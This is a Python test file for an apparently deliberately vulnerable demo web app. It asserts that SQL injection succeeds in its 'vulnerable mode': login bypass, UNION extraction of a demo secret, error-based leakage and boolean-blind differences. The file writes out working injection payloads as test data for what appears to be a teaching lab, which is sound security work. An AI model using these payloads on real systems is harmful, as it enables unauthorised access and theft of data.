"""In vulnerable mode, the classic payloads work."""

BYPASS = {"username": "' OR '1'='1' --", "password": "x"}
UNION = "' UNION SELECT id, name, value FROM secrets -- "


def test_auth_bypass_logs_in(vulnerable_app):
    c = vulnerable_app.test_client()
    r = c.post("/api/login", data=BYPASS)
    assert r.status_code == 200, r.data
    assert r.get_json()["user"]["username"] == "alice"


def test_union_extracts_secret(vulnerable_app):
    c = vulnerable_app.test_client()
    r = c.get("/api/search", query_string={"q": UNION})
    assert r.status_code == 200, r.data
    body = r.get_json()
    # The UNION payload maps (id, name, value) into the transaction columns.
    descriptions = [row["description"] for row in body["rows"]]
    assert "DV{demo_secret_value}" in descriptions


def test_error_based_leaks_schema(vulnerable_app):
    c = vulnerable_app.test_client()
    r = c.get("/api/search", query_string={"q": "'"})
    assert r.status_code == 500
    assert "Database error" in r.get_json()["error"]


def test_boolean_blind_changes_page(vulnerable_app):
    c = vulnerable_app.test_client()
    t = c.get("/api/search", query_string={"q": "x' OR '1'='1' -- "}).get_json()["rows"]
    f = c.get("/api/search", query_string={"q": "x' OR '1'='2' -- "}).get_json()["rows"]
    assert len(t) > len(f)


def test_html_pages_vulnerable(vulnerable_app):
    c = vulnerable_app.test_client()
    # Auth bypass via HTML login form reaches /account.
    r = c.post("/login", data=BYPASS, follow_redirects=True)
    assert r.status_code == 200
    assert b"Alice Anderson" in r.data
    assert b"ACC001-A" in r.data

    # UNION extraction via HTML search page leaks secret.
    r = c.get("/search", query_string={"q": UNION})
    assert r.status_code == 200
    assert b"DV{demo_secret_value}" in r.data

    # Error-based via HTML search page leaks database error.
    r = c.get("/search", query_string={"q": "'"})
    assert b"Database error" in r.data

    # Boolean blind changes HTML page content.
    t_html = c.get("/search", query_string={"q": "x' OR '1'='1' -- "}).data
    f_html = c.get("/search", query_string={"q": "x' OR '1'='2' -- "}).data
    assert len(t_html) > len(f_html)